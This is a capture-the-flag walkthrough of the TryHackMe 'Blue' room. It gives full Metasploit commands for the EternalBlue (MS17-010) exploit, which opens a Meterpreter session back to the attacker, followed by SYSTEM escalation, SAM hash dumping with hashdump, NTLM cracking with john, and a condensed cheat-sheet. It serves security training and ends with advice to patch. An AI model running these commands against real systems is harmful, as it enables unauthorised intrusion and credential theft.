# TryHackMe: Blue
> Room URL: https://tryhackme.com/room/blue
> Date completed: 2026‑12‑24
> Difficulty: Easy
> Category: Cyber Security 101 / CTF‑Practice‑EternalBlue‑MS17‑010‑Metasploit‑Windows‑Exploit

## Room Goal
Classic beginner‑level practical CTF room. Exploit the **MS17‑010 (EternalBlue)** SMBv1 vulnerability on a vulnerable Windows target machine. Full penetration‑testing workflow: port scanning → vulnerability detection → exploit with Metasploit → gain Meterpreter session → privilege escalation → dump local password hashes → find system flag files. Great hands‑on practice consolidating Nmap and Metasploit knowledge.

## Prerequisites
- Completed Metasploit series (Introduction, Exploitation, Meterpreter)
- Understand MS17‑010 EternalBlue background (SMBv1 kernel vulnerability, WannaCry ransomware)
- Lab: AttackBox + deployable Windows VM (`MACHINE_IP`). No login credentials given; full access gained via exploit.

## Tasks Breakdown (step‑by‑step room workflow)

### Task 1 — Recon
- Room overview: Target machine is vulnerable to MS17‑010 EternalBlue SMB exploit. We will perform full attack chain: recon → detect vulnerability → exploit → post‑exploitation to capture flags.
- Learning Objectives:
  - Recon target host with Nmap port‑scan
  - Detect MS17‑010 EternalBlue vulnerability
  - Use Metasploit to exploit and get Meterpreter session
  - Post‑exploitation: dump SAM hashes, locate three flag files
- Deploy lab Windows VM, start AttackBox. Mark task finished.

Recon workflow:
1. Run Nmap scan against `MACHINE_IP`.
    ```bash
    nmap -sV MACHINE_IP
    ```
2. Observe port 445 (SMB) open.
3. You can run the Metasploit auxiliary scanner module to confirm EternalBlue vulnerability:
    ```msf6
    use auxiliary/scanner/smb/smb_ms17_010
    set RHOSTS MACHINE_IP
    run
    ```
> Positive output confirms host is vulnerable to MS17‑010 EternalBlue.
- Answer recon lab‑questions; mark task done.

### Task 2 — Gain Access
Exploit the MS17‑010 vulnerability using Metasploit:
```msf6
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS MACHINE_IP
set LHOST AttackBox_IP
exploit
```
- On success you receive a **Meterpreter session**.
> Troubleshooting note: Exploit may not succeed on every single attempt; re‑run `exploit` if it fails (kernel pool grooming can be hit‑or‑miss).
- Once you land at `meterpreter >` prompt you have access to target Windows machine.
- Answer gain‑access lab‑questions; mark task complete.

### Task 3 — Escalate
The EternalBlue exploit usually gives you NT AUTHORITY\SYSTEM privileges directly, but confirm your privileges inside Meterpreter:
```meterpreter
getuid
```
- If you are not already SYSTEM, run `getsystem` to attempt privilege escalation.
> SYSTEM is highest Windows local privilege; allows dumping SAM credential hashes.
- Dump local Windows SAM hashes (two options):
1. Meterpreter built‑in:
    ```meterpreter
    hashdump
    ```
2. Background session and run Metasploit post‑module:
    ```meterpreter
    background
    use post/windows/gather/smart_hashdump
    set SESSION 1
    run
    ```
- Save these NTLM hashes; room questions ask for extracted hash values.
- Answer escalation lab‑questions; mark task finished.

### Task 4 — Cracking
> Optional step: You can crack dumped NTLM hashes with John‑the‑Ripper / Hashcat.
Example with john:
```bash
john --format=ntlm hashes.txt
```
- This task answers questions relating to cracked password values.
- Answer cracking knowledge‑check; mark task done.

### Task 5 — Find Flags
You need to locate **three separate flags** on the compromised Windows filesystem.
Common locations to check:
- Administrator Desktop
- Other user profile Desktop folders
- System directories

Meterpreter commands for searching:
```meterpreter
sysinfo
pwd
ls
cd C:\
dir /s flag*.txt       # if you drop into native windows shell with `shell`
search -f flag*.txt    # meterpreter native search command
```
> `search -f flag*.txt` is very useful; recursively hunt for files matching filename pattern across target drives.

When you find each flag file:
```meterpreter
cat flag.txt
# or download back to attacker machine
download flag.txt
```
Record all three flag strings for submission.
> Flag locations are spread across different user/system directories on the VM.
- Retrieve all three flags; submit answers, mark task complete.

### Task 6 — Conclusion
Recap full attack chain for Blue room:
1. Recon with Nmap, discover port 445 SMB open.
2. Use Metasploit auxiliary scanner to confirm MS17‑010 EternalBlue vulnerability.
3. Launch `ms17_010_eternalblue` exploit module, obtain Meterpreter session.
4. Verify high‑privilege SYSTEM access, dump SAM local password hashes.
5. (Optional) Crack NTLM hashes with John‑the‑Ripper.
6. Search filesystem to collect all three challenge flags.

> Real‑world context: MS17‑010 EternalBlue is the exploit used by the WannaCry global ransomware outbreak in 2017. Unpatched legacy Windows machines exposed SMB port 445 to internet are extremely dangerous. Always apply Windows security patches.
- Reading‑only conclusion task; mark finished.

## What I Learned
- Complete hands‑on pentest workflow: recon → vulnerability validation → exploitation → privilege escalation → credential dumping → loot collection (flags).
- MS17‑010 EternalBlue targets SMBv1 port 445; exploit may require multiple attempts to succeed due to kernel‑pool grooming behaviour.
- Successful EternalBlue exploit typically gives direct **NT AUTHORITY\SYSTEM** privileges.
- `hashdump` inside Meterpreter extracts local Windows SAM NTLM password‑hashes; these can be cracked with John‑the‑Ripper / Hashcat.
- Meterpreter `search -f filenamepattern.txt` efficiently recursively searches target hard‑drive for loot files like flags.
- Real‑world lesson: Unpatched Windows systems exposing SMB port 445 are high‑risk; MS17‑010 was weaponised by WannaCry ransomware. Patching is critical defence.

## Challenges & Observations
> - EternalBlue exploit can fail intermittently; don’t give up, re‑run `exploit`.
> - Port 445 is SMB; many organisations now block port 445 inbound from public internet as a basic defence‑in‑depth measure.
> - `hashdump` requires SYSTEM‑level privileges; will fail if you are running as regular user.
> - Meterpreter `search -f flag*.txt` saves manually traversing every single directory on large Windows file‑systems.

## Useful Notes
> Blue Room Cheat‑Sheet
```bash
# Recon from AttackBox
nmap -sV MACHINE_IP
```
```msfconsole
# Check for MS17‑010
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS MACHINE_IP
run

# Exploit
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS MACHINE_IP
set LHOST YOUR_ATTACKBOX_IP
exploit
```
```meterpreter
getuid
getsystem
hashdump
search -f flag*.txt
cat flag.txt
download flag.txt
background
```
```bash
# Optional hash cracking
john --format=ntlm sam_hashes.txt
```

## Personal Takeaways
> Blue is an excellent beginner‑friendly CTF exercise putting together everything learned in the Metasploit learning path. It simulates a real‑world threat vector (WannaCry/EternalBlue). This room demonstrates the full kill‑chain: recon, vulnerability validation, exploitation, credential dumping and loot collection. Even simple old vulnerabilities can have massive impact on unpatched systems.
